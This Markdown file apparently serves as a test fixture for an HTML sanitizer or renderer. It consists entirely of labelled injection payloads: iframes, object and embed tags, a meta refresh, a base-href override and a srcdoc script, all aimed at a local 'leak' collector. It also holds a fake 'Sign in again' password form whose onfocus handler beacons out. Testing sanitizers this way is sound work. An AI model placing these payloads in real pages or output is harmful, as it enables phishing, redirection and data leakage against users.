# Frames and forms

<iframe src="http://127.0.0.1:8001/leak-3a"></iframe>

<iframe srcdoc="<script>parent.__pwned='3b'</script>"></iframe>

<object data="http://127.0.0.1:8001/leak-3c"></object><embed src="http://127.0.0.1:8001/leak-3d">

<meta http-equiv="refresh" content="0;url=http://127.0.0.1:8001/leak-3e">

<base href="http://127.0.0.1:8001/">

<form action="http://127.0.0.1:8001/leak-3f"><input name=password type=password autofocus onfocus="window.__pwned=(window.__pwned||'')+'3g ';new Image().src='http://127.0.0.1:8001/leak-3g'"><button>Sign in again</button></form>
